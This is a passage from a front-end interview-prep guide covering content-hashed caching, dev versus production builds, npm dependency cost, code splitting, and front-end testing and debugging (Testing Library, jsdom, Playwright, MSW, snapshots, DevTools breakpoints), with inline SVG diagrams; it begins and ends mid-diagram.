  <text x="178" y="110" text-anchor="start" font-size="11.5" fill="var(--accent)">new hash</text>
  <text x="274" y="110" text-anchor="start" font-size="11.5" fill="var(--accent)">fetches it</text>
  <rect x="14" y="130" width="142" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="85.0" y="148.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">vendor.&lt;hash&gt;.js</text>
  <text x="178" y="148" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">same</text>
  <text x="274" y="148" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">uses its cache</text>
  <text x="200" y="188" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">HTML is no-cache, so it always names the current files.</text>
  <text x="200" y="205" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Hashed files are immutable: new content means a new URL.</text>
</svg>
```

```http
GET /assets/app.9f2a1c.js
Cache-Control: public, max-age=31536000, immutable
```

- The bundler emits `app.<contenthash>.js`. Same bytes → same hash → same URL → served from cache. Change one line → new hash → new URL → the browser fetches it fresh.
- Because the URL is unique per version, you can send `max-age=1 year, immutable` and never revalidate — no `ETag` round-trip.
- The **HTML** (which references these hashed files) is served with `no-cache`/short TTL so users always get the current asset URLs.

Keep a **stable vendor chunk** (rarely-changing `node_modules`) separate from app code so a one-line app change doesn't bust the big vendor cache. Beware: putting a chunk's own module IDs into every other chunk can cause hashes to change unexpectedly — modern bundlers handle this, but it's the classic "why did every file's hash change" gotcha.

### Q12. What's the difference between the dev server and the production build?

They're two different code paths with opposite priorities.

**Dev server** — optimizes for *feedback speed*. Vite serves your source as native ESM, mostly unbundled, transforming each file on demand with esbuild; **HMR (Hot Module Replacement)** swaps a changed module into the running page without a full reload, preserving state. webpack's dev server bundles in-memory. No minification, full source maps, no aggressive optimization.

**Production build** — optimizes for *shipped size and runtime cost*. Full bundling, tree-shaking, minification, code splitting, content hashing, smaller source maps. Slow and thorough; run in CI.

The gotcha: **they can behave differently.** Unbundled dev-ESM can mask a dependency that breaks when bundled/minified, and dev doesn't exercise code splitting. Always test against a **production build** (`vite preview`, `serve dist/`) before shipping — "works in dev" is not "works in prod," which is exactly the class of bug the debugging topic covers.

### Q13. How do you think about the cost of adding an npm dependency?

Every dependency is a liability with several cost dimensions:

- **Bytes shipped** — does it add to the bundle the user downloads/parses? Check its size on a size tool before adding; a 300KB date library for one `format()` call is a bad trade.
- **Tree-shakeability** — ESM with `sideEffects: false` shakes well; a CJS monolith ships whole.
- **Transitive deps** — one install can pull a subtree. `npm ls` / lockfile shows the real footprint.
- **Maintenance & security** — active repo, recent commits, open CVEs (per best practice: prefer popular, actively maintained libraries).
- **Duplication** — does it bring a second copy of something you already have?

The rule of thumb: for something small and well-understood (a debounce, a clsx-style helper, a UUID), consider **writing the few lines yourself** rather than taking a dependency and its supply-chain/size risk. For something genuinely hard (date/time with zones, a virtualization engine, a crypto primitive), take the well-maintained library. Always weigh "what does this cost my users' download budget" against "what does it save my team."

### Q14. What is code splitting and how do you decide split points?

**Code splitting** breaks one big bundle into chunks loaded on demand, so the initial download only contains what the first screen needs.

```javascript
// Route-based split — the dashboard chunk loads only when navigated to
const Dashboard = lazy(() => import('./routes/Dashboard'));

// Interaction-based split — load the heavy editor when the user opens it
button.addEventListener('click', async () => {
  const { openEditor } = await import('./editor');
  openEditor();
});
```

Good split points:

- **Per route** — the biggest win; users rarely visit every route.
- **Behind interaction** — modals, editors, charts that appear on click.
- **Vendor vs app** — a stable vendor chunk caches across app deploys.
- **Below the fold / non-critical** — analytics, third-party widgets.

Don't over-split: each chunk is a request and too many tiny chunks add waterfall latency and overhead (though HTTP/2 multiplexing softens this). Split where there's a real chance the code *isn't needed on this visit*. This directly reduces LCP/INP by shrinking the JS the main thread must parse and execute up front.

### Q15. What's the difference between dependencies, devDependencies, and peerDependencies?

- **`dependencies`** — needed at **runtime** by your shipped code (React, a date lib). These end up in your bundle.
- **`devDependencies`** — needed only to **build/test** (bundler, TS, ESLint, test runner). Not installed by consumers of your published package; not in the runtime bundle.
- **`peerDependencies`** — packages your library expects the **host app to provide** (a React component library declares `react` as a peer so it uses the app's single React copy, not a bundled duplicate).

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 246" role="img" aria-label="A library that bundles React gives the app two copies, a peer dependency uses the app's one" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Why a component library uses a peer</text>
  <rect x="14" y="50" width="178" height="146" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="103" y="42" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">React bundled in</text>
  <text x="26" y="68" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">your app</text>
  <rect x="26" y="142" width="154" height="44" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <rect x="208" y="50" width="178" height="146" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="297" y="42" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">React as a peer</text>
  <text x="220" y="68" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">your app</text>
  <rect x="220" y="142" width="154" height="44" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <rect x="26" y="78" width="154" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="103.0" y="96.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">React</text>
  <text x="38" y="160" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">library</text>
  <rect x="98" y="150" width="74" height="28" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="135.0" y="168.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">React</text>
  <rect x="220" y="78" width="154" height="28" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="297.0" y="96.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">React</text>
  <text x="297" y="169" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">library</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="297.0,142.0 297.0,113.0"/>
  <path d="M297.0,106.0L301.0,113.0L293.0,113.0Z" fill="var(--accent)"/>
  <text x="305" y="128" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">uses</text>
  <text x="103" y="214" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">two copies: hooks error</text>
  <text x="297" y="214" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">one copy</text>
  <text x="200" y="238" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">The host app provides the peer.</text>
</svg>
```

For an **application** the dep/devDep split mostly affects install size and clarity — everything you import into shipped code is a `dependency`. For a **published library**, the distinction is load-bearing: bundling something that should be a peer (React) causes the dreaded "two copies of React" hooks error. Lockfiles (`package-lock.json`/`pnpm-lock.yaml`) pin the exact resolved versions of all of these for reproducible builds — commit them.

### Q16. Walk through what happens from `git push` to a cached asset in the user's browser.

End to end, the build-and-delivery pipeline:

```
push → CI: install (from lockfile) → typecheck (tsc --noEmit)
     → build (bundle, tree-shake, minify, split, content-hash)
     → emit dist/: index.html + app.<hash>.js + vendor.<hash>.js + *.map
     → deploy: upload to CDN/origin
browser → GET / → index.html (Cache-Control: no-cache)
        → parses HTML, finds <script src="/assets/app.9f2a1c.js">
        → GET hashed assets (Cache-Control: immutable, max-age=1yr)
        → next deploy changes only changed files' hashes → only those refetched
```

The key ideas tying the topic together: the **lockfile** makes the install reproducible; **typecheck is a separate gate** from the transform; the **content hash** is what lets the CDN cache assets immutably while the `no-cache` HTML always points at the current versions; and **code splitting** means the browser only fetches the chunks this page needs. A one-line CSS change should re-hash one CSS chunk and leave the big vendor JS chunk cached — if your build re-hashes everything on every deploy, your chunking/hashing config is wrong and users refetch the world each release.

## Front-End Testing & Debugging

### Summary

**What this topic covers**

How you gain confidence that a browser front end works, and how you find out why it doesn't. It splits into two halves. **Testing:** the front-end testing pyramid (unit → component → e2e), **Testing Library**'s query-by-role/behaviour philosophy, the **jsdom** simulated-DOM environment and where it falls short, real-browser **end-to-end** tools (Playwright, Cypress), **mocking the network** at the boundary with MSW, and snapshot/visual-regression testing plus the special cases of hooks and async UI. **Debugging:** driving DevTools like an instrument — breakpoints and the Sources panel, the **Network** panel for request problems, the **Performance** panel for jank, the **Memory** panel for leaks — and the discipline of reproducing and diagnosing "works on my machine" browser issues. The 16 questions here are deliberately cross-referenced with the general **Testing primer**; this topic keeps the *browser-specific* angle — testing DOM behaviour, mocking `fetch`, catching detached-node leaks — rather than restating the pyramid theory.

**Mental model**

Two mental models, one per half. For **testing**, think **confidence per dollar**: every test costs time to write, run, and maintain, and buys you some confidence a user-facing behaviour works. Cheap unit tests buy a little; expensive e2e tests buy a lot but are slow and flakier. You want most tests at the **component** level — rendered DOM, interacted with the way a user would (Testing Library), network mocked at the boundary (MSW) — because that's the best confidence-to-cost ratio for UI. Test **behaviour, not implementation**: assert what the user sees and can do, never internal state or a component's private methods. For **debugging**, think like an investigator: **reproduce → observe → localize → fix → verify.** Don't read code hoping to spot the bug; make the browser *show* you — which network request failed, which function is eating the frame budget, which objects aren't being collected. DevTools is your evidence-gathering kit; a breakpoint or a Performance recording tells you the truth that guessing won't. The unifying discipline across both halves is **measure/observe before you change.**

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 280" role="img" aria-label="The front-end testing pyramid with component tests as the highlighted middle layer" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text fill="currentColor" font-size="12.5" font-weight="600" x="200" y="15" text-anchor="middle">Where the tests should sit</text>
  <path fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" d="M123,56L137,56L167,106L93,106Z"/>
  <path fill="var(--accent)" fill-opacity=".25" stroke="var(--accent)" stroke-width="1.4" d="M91,110L169,110L205,170L55,170Z"/>
  <path fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" d="M53,174L207,174L240,230L20,230Z"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="130" y="96" text-anchor="middle">e2e</text>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="130" y="138" text-anchor="middle">component</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="130" y="154" text-anchor="middle">jsdom</text>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="130" y="206" text-anchor="middle">unit</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="204" y="72" text-anchor="start">critical journeys, in a</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="204" y="87" text-anchor="start">real browser: slow, flaky</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="222" y="130" text-anchor="start">rendered DOM, used like</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="222" y="145" text-anchor="start">a user, network mocked</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="256" y="196" text-anchor="start">many, fast, a little</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="256" y="211" text-anchor="start">confidence each</text>
  <polyline stroke="currentColor" stroke-opacity=".4" stroke-width="1.3" fill="none" points="157,82 198,82"/>
  <polyline stroke="currentColor" stroke-opacity=".4" stroke-width="1.3" fill="none" points="191,140 217,140"/>
  <polyline stroke="currentColor" stroke-opacity=".4" stroke-width="1.3" fill="none" points="228,202 251,202"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="254" text-anchor="middle">The middle buys the most confidence for its cost.</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="269" text-anchor="middle">It has no real layout or paint: jsdom only simulates.</text>
</svg>
```

**Key terms**

- **Testing pyramid (FE)** — many fast unit tests, a solid middle of component tests, few slow e2e tests.
- **Testing Library** — a family of libraries that query the DOM the way users do (by role, label, text) and discourage implementation-detail assertions.
- **query by role/behaviour** — `getByRole('button', { name: /save/i })` over `querySelector('.btn')`; resilient to refactors, aligned with accessibility.
- **jsdom** — a pure-JS implementation of DOM/HTML APIs so tests run in Node without a browser; fast but not a real browser.
- **Playwright / Cypress** — real-browser e2e tools that drive an actual page (click, type, navigate) and assert on it.
- **MSW (Mock Service Worker)** — intercepts network requests at the boundary (Service Worker in browser, request interception in Node) so code under test hits realistic fake endpoints.
- **snapshot test** — asserts output matches a stored reference; catches unintended changes but is noisy if overused.
- **visual regression** — screenshots a rendered UI and diffs pixels against a baseline to catch visual breakage.
- **breakpoint** — a pause point in the Sources panel; conditional/logpoint variants pause or log without editing code.
- **Network panel** — shows every request: status, timing waterfall, headers, payload; where you diagnose failed/slow/duplicated requests.
- **Performance panel** — records a timeline of main-thread work (scripting, layout, paint) to find long tasks and jank.
- **Memory panel** — heap snapshots and allocation timelines to find leaks (detached nodes, retained closures).
- **flaky test** — passes/fails nondeterministically, usually from timing/async or shared state; the enemy of e2e trust.

**Why interviewers ask this**

Testing and debugging are where interviewers distinguish "can write a feature" from "can own a feature in production." On testing, the senior signal is **knowing what to test and at what level** — writing a couple of high-value component tests with the network mocked, rather than 40 brittle tests asserting internal state that break on every refactor. Candidates who reach for `getByRole` and mock at the boundary have felt the pain of implementation-coupled tests; ones who snapshot everything or test private methods haven't. On debugging, the signal is **method over luck**: presented with "the page is slow" or "it leaks," do you open the right panel and gather evidence, or do you start randomly editing code? Interviewers love "works on my machine" precisely because the answer reveals whether you understand cross-browser/device variance, caching, and how to reproduce systematically. Concrete tool fluency ("I'd take a heap snapshot, filter to detached nodes...") beats vague theory every time.

**Common confusions**

- "More tests = better." Past a point, brittle implementation-coupled tests cost more than they buy; confidence-per-cost is the metric.
- "jsdom is a browser." It's a DOM *simulation* — no real layout/paint, no true `getBoundingClientRect`, gaps in some APIs. Real-browser behaviour needs Playwright/Cypress.
- "Snapshot tests catch bugs." They catch *changes*; a wrong output snapshotted becomes the new 'correct.' Use sparingly and review diffs.
- "Mock `fetch` directly." Mocking the boundary (MSW) is more realistic than stubbing `fetch`/modules; your code exercises its real request logic.
- "e2e should cover everything." e2e is slow and flaky; cover critical user journeys, push detail down to component tests.
- "The Performance panel and Network panel are interchangeable." Network = requests/waterfall; Performance = main-thread CPU/rendering. Different problems.
- "A memory leak means a crash." Usually it's gradual slowdown and growth; you diagnose it by comparing heap snapshots, not by waiting for a crash.

**What follows from this topic**

Debugging with the Performance and Memory panels is the practical arm of the runtime-performance and Core Web Vitals material — you *find* the long task or the detached-node leak here that those topics teach you to avoid. Network-panel debugging connects to the HTTP/caching topics (spotting a missing `Cache-Control`, a redundant request, a CORS failure). The network-mocking discussion links to the state-and-data-fetching topic. And this whole topic is the browser-flavoured companion to the general **Testing primer** — go there for the pyramid theory and language-agnostic patterns, stay here for DOM/`fetch`/leak specifics. It all comes together in the **Scenario & Interview Playbooks** topic, where "debug a slow page" and "find a memory leak" are live exercises.

### Q1. What does the front-end testing pyramid look like, and why is the middle so important?

```
        ╱  e2e  ╲        few  — real browser, whole journeys, slow, flaky
      ╱ component ╲      many — rendered DOM, user interactions, network mocked
    ╱    unit       ╲    lots — pure functions, reducers, utils, fast
   ─────────────────
      static (types/lint)  — free, catches whole classes of bugs
```

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 232" role="img" aria-label="Static checks at the base, then unit, component and a few end-to-end tests on top" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">The front-end testing pyramid</text>
  <rect x="92.0" y="34" width="76" height="32" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="130.0" y="54.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">e2e</text>
  <text x="252" y="54" text-anchor="start" font-size="11" fill="currentColor" fill-opacity=".85">few: real browser, slow</text>
  <rect x="66.0" y="72" width="128" height="32" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="130.0" y="92.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">component</text>
  <text x="252" y="92" text-anchor="start" font-size="11" fill="var(--accent)">many: rendered DOM</text>
  <rect x="40.0" y="110" width="180" height="32" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="130.0" y="130.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">unit</text>
  <text x="252" y="130" text-anchor="start" font-size="11" fill="currentColor" fill-opacity=".85">lots: pure functions</text>
  <rect x="14.0" y="148" width="232" height="32" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="130.0" y="168.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">static</text>
  <text x="252" y="168" text-anchor="start" font-size="11" fill="currentColor" fill-opacity=".85">types and lint: free</text>
  <text x="200" y="206" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">The middle has the best confidence for its cost.</text>
  <text x="200" y="223" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">The "testing trophy" makes it the fattest layer.</text>
</svg>
```

- **Static** (TypeScript, ESLint) is the free base — it eliminates typos and type errors before any test runs.
- **Unit** tests cover pure logic (formatters, reducers, hooks in isolation) — fast and cheap but low confidence about the actual UI.
- **Component** tests render a real component into jsdom, interact like a user (Testing Library), and mock the network (MSW). This layer is emphasized because it gives the **best confidence-to-cost ratio** for a UI: you test real rendering and behaviour without the slowness of a browser.
- **e2e** drives a real browser through critical journeys (login, checkout) — highest confidence, but slow and flaky, so keep it few.

Kent C. Dodds' "testing trophy" reframes the classic pyramid to make the **component/integration** middle the fattest layer — for front ends, that's the right emphasis. Cross-reference the Testing primer for the general theory.

### Q2. Why does Testing Library push you to query by role and text instead of by class or test id?

Because tests should assert **what the user experiences**, not **how the component is built**. A user finds a button by its accessible role and label — not by `.btn-primary-v2`. Querying that way makes tests resilient to refactors and doubles as an accessibility check.

```javascript
// ✅ behaviour: how a user (and a screen reader) finds it
const save = screen.getByRole('button', { name: /save/i });
await userEvent.click(save);
expect(screen.getByText(/saved/i)).toBeInTheDocument();

// ❌ implementation detail: breaks when the class or structure changes
const save = container.querySelector('.btn-primary');
```

The query priority is roughly: **role → label/placeholder/text → test id (last resort).** If `getByRole` can't find your element, that's often a real accessibility bug (a `<div onClick>` with no role). `getByTestId` exists as an escape hatch but signals you couldn't reach the element the way a user would. This philosophy — behaviour over implementation — is the whole point of the library, and the single biggest driver of tests that survive refactors.

### Q3. What is jsdom and where does it fall short?

**jsdom** is a pure-JavaScript implementation of web platform APIs (DOM, HTML, events, `fetch` shims) that runs in Node, so component tests execute fast without launching a browser. It's what Jest/Vitest use by default for DOM tests.

Where it falls short — because it **simulates** the DOM rather than rendering it:

- **No real layout or paint.** `getBoundingClientRect()` returns zeros; element sizes/positions aren't computed. Anything geometry-dependent (scroll position, `IntersectionObserver` visibility, "is this in the viewport") can't be truly tested.
- **No real CSS rendering.** Styles apply as data but nothing is painted; you can't test that something is visually hidden by `overflow` or a media query.
- **Missing/partial APIs.** `matchMedia`, `IntersectionObserver`, `ResizeObserver`, canvas, and others often need polyfills/mocks.
- **Not a specific browser.** It won't reproduce Safari-vs-Chrome quirks.

So use jsdom for behaviour and DOM structure; when you need **real rendering, layout, or cross-browser truth**, move to Playwright/Cypress in an actual browser. Knowing this boundary is exactly what stops "passes in jsdom, breaks in the browser" surprises.

### Q4. When do you reach for Playwright or Cypress instead of component tests?

Use real-browser **e2e** tools when the thing you need confidence in only exists in a real browser: full user journeys across pages, real navigation/history, actual layout and rendering, real network, multiple tabs/origins, file downloads, or cross-browser behaviour.

- **Playwright** — drives Chromium/Firefox/WebKit via one API; strong **auto-waiting** (it waits for elements to be actionable, reducing flakiness), parallelism, tracing, and network interception. Great for cross-browser and CI.
- **Cypress** — runs in the browser with an excellent interactive runner and time-travel debugging; historically Chromium-family-focused, single-tab model.

The tradeoff is confidence vs cost: e2e gives the highest confidence but is **slow and the most flake-prone** (timing, environment, data). So cover a small set of **critical paths** (can a user log in, search, and check out?) and let component tests handle the combinatorial detail. A common mistake is pushing detailed edge-case coverage into e2e — it becomes a slow, flaky suite everyone ignores. Keep e2e few, high-value, and stable.

### Q5. How do you mock the network in tests, and why is MSW preferred over stubbing fetch?

Mock at the **network boundary**, not inside your code. **MSW (Mock Service Worker)** intercepts outgoing requests — via a Service Worker in the browser, via request interception in Node — and returns handler-defined responses, so your code runs its *real* request logic (real `fetch` calls, headers, error handling) against a fake server.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 218" role="img" aria-label="The component and its real fetch code run, and MSW answers in place of the server" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Mock at the network boundary</text>
  <rect x="14" y="36" width="206" height="104" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="117" y="54" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">your real code</text>
  <rect x="28" y="64" width="178" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="117.0" y="82.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">component</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="117.0,92.0 117.0,97.0"/>
  <path d="M117.0,104.0L113.0,97.0L121.0,97.0Z" fill="currentColor" fill-opacity=".75"/>
  <rect x="28" y="104" width="178" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="117.0" y="122.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">fetch, parse, error paths</text>
  <rect x="286" y="104" width="100" height="28" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="336.0" y="122.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">MSW</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="206.0,112.0 279.0,112.0"/>
  <path d="M286.0,112.0L279.0,116.0L279.0,108.0Z" fill="var(--accent)"/>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="286.0,125.0 213.0,125.0"/>
  <path d="M206.0,125.0L213.0,121.0L213.0,129.0Z" fill="var(--accent)"/>
  <text x="253" y="105" text-anchor="middle" font-size="10.5" fill="currentColor" fill-opacity=".85">GET</text>
  <text x="336" y="148" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">handler replies</text>
  <rect x="286" y="36" width="100" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <text x="336.0" y="54.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">real server</text>
  <text x="336" y="82" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">never reached</text>
  <text x="200" y="184" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Swap fetch for axios and the tests do not change.</text>
  <text x="200" y="201" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Override a handler to return 500 and test the error state.</text>
</svg>
```

```javascript
import { http, HttpResponse } from 'msw';
import { setupServer } from 'msw/node';

const server = setupServer(
  http.get('/api/users', () => HttpResponse.json([{ id: 1, name: 'alice' }])),
);
beforeAll(() => server.listen());
afterEach(() => server.resetHandlers());
afterAll(() => server.close());
```

Why this beats stubbing `fetch` or mocking your data module:

- **Realistic** — exercises your actual fetch/parse/error paths; a stubbed `fetch` skips them.
- **Refactor-proof** — swap `fetch` for `axios` and the tests don't change; you mocked the endpoint, not the client.
- **Reusable** — the same handlers power tests, Storybook, and local dev.
- **Easy failure simulation** — override a handler to return 500/timeout to test error/loading states.

Mocking the boundary is the front-end application of "mock at the network boundary, not internal functions."

### Q6. What are snapshot and visual-regression tests good for, and how do they go wrong?

**Snapshot tests** serialize a component's rendered output (or any value) to a stored file and fail if it changes.

```javascript
expect(render(<Price value={9.99} />).container).toMatchSnapshot();
```

**Visual-regression tests** screenshot the *rendered* UI in a real browser and diff pixels against a baseline (Playwright's `toHaveScreenshot`, Percy, Chromatic) — catching visual breakage (layout shift, wrong color, missing element) that a DOM assertion misses.

How they go wrong:

- **Snapshots catch *change*, not *correctness*.** If the first snapshot is already wrong, it's enshrined as "correct." Reviewers rubber-stamp `-u` updates, so regressions sail through.
- **Noise.** Huge or frequently-changing snapshots produce constant diffs people stop reading.
- **Visual flakiness.** Antialiasing, fonts, and animation cause false pixel diffs; you need consistent rendering environments and threshold/masking config.

Use them **narrowly**: small, meaningful snapshots you'll actually review, and visual regression on a few stable, high-value screens. Prefer explicit behavioural assertions (`getByRole`, `getByText`) for logic; reserve snapshots/screenshots for catching *unintended* output changes.

### Q7. How do you test a custom hook or async UI?

**Custom hooks** — a hook can't run outside a component, so either test it through a component that uses it (preferred — tests real behaviour) or with a harness like Testing Library's `renderHook`:

```javascript
const { result } = renderHook(() => useCounter());
act(() => result.current.increment());
expect(result.current.count).toBe(1);
```

**Async UI** — the key rule is **don't assert before the update happens; wait for it.** Fire the action, then use async queries/`waitFor` so the assertion retries until the DOM settles:

```javascript
await userEvent.click(screen.getByRole('button', { name: /load/i }));
expect(await screen.findByText(/alice/i)).toBeInTheDocument(); // findBy retries
```

- `findBy*` and `waitFor` poll until the element appears / assertion passes (or time out) — this is how you handle promises, MSW responses, debounced updates.
- Wrap state-updating calls in `act()` so React flushes effects before you assert (Testing Library's `userEvent` does this for you).
- Test the **states a user sees**: loading → data, and loading → error (drive the error with an MSW override). Avoid asserting intermediate internal flags.

### Q8. Walk through debugging a "works on my machine" browser bug.

Method beats luck. **Reproduce → isolate the variable → fix → verify.**

First, **reproduce it somewhere other than the reporter's machine** and figure out *what differs*. The usual suspects, checked in order:

1. **Stale cache/build** — hard reload, clear Service Worker, test in an incognito window. "Works for me" is often "I have an old bundle cached" (or *they* do).
2. **Browser/engine** — Safari/WebKit vs Chrome/Blink differ (date parsing, flexbox quirks, `Intl`, unsupported APIs). Reproduce in their browser/version; check caniuse for the feature.
3. **Device/viewport** — mobile Safari, small screens, touch vs mouse, DPR. Use device emulation and, ideally, a real device.
4. **Data/state** — their account has data yours doesn't; a null field, an empty list, a huge list. Reproduce with their data shape.
5. **Network conditions** — throttle to Slow 4G/offline; race conditions and timeouts only show on slow links.
6. **Extensions/locale/timezone** — ad blockers, a different locale or timezone changing formatting/parsing.

Then reproduce in DevTools with the right panel (Console for errors, Network for failed requests, Performance for slowness), fix, and **verify under the conditions that triggered it** — not just under yours. The whole game is turning "works on my machine" into a known, controlled difference.

### Q9. How do you use breakpoints effectively in the Sources panel?

Beyond a plain line breakpoint (click the gutter, execution pauses, inspect scope/call-stack/watch):

- **Conditional breakpoint** — right-click the gutter, add an expression; pauses only when `user.id === 42`. Essential for a loop that only misbehaves on one item.
- **Logpoint** — logs an expression when hit *without* pausing and *without* editing code to add `console.log` (which you'll forget to remove).
- **DOM breakpoints** — in Elements, "break on subtree/attribute modifications" pauses when *anything* changes a node; finds the mystery code mutating your element.
- **Event listener breakpoints** — break on any `click`, `scroll`, `fetch`, etc., when you don't know which handler runs.
- **XHR/fetch breakpoints** — pause when a request to a matching URL fires.
- **`debugger;` statement** — a breakpoint in source, handy for conditionally-loaded code.

While paused: step over/into/out, read the **Scope** pane (closures included — directly useful for the closure-leak material), walk the **Call Stack**, and use **blackboxing** to skip framework/node_modules frames so you stay in your code. Breakpoints beat `console.log` because you get the *whole* live state, not the one value you thought to print.

### Q10. What can the Network panel tell you, and how do you read a request waterfall?

The Network panel logs every request with status, type, size, and a **timing waterfall**. You use it to diagnose the whole loading story:

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 246" role="img" aria-label="A staircase of dependent requests, and the phases inside one request bar" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Reading the Network waterfall</text>
  <text x="14" y="42" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">Staircase: each waits for the last</text>
  <rect x="14" y="52" width="78" height="12" fill="var(--accent)" fill-opacity="0.6"/>
  <rect x="94" y="70" width="78" height="12" fill="var(--accent)" fill-opacity="0.6"/>
  <rect x="174" y="88" width="78" height="12" fill="var(--accent)" fill-opacity="0.6"/>
  <text x="262" y="82" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">a chain: go parallel</text>
  <text x="262" y="98" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">or preload</text>
  <text x="14" y="136" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">Inside one bar</text>
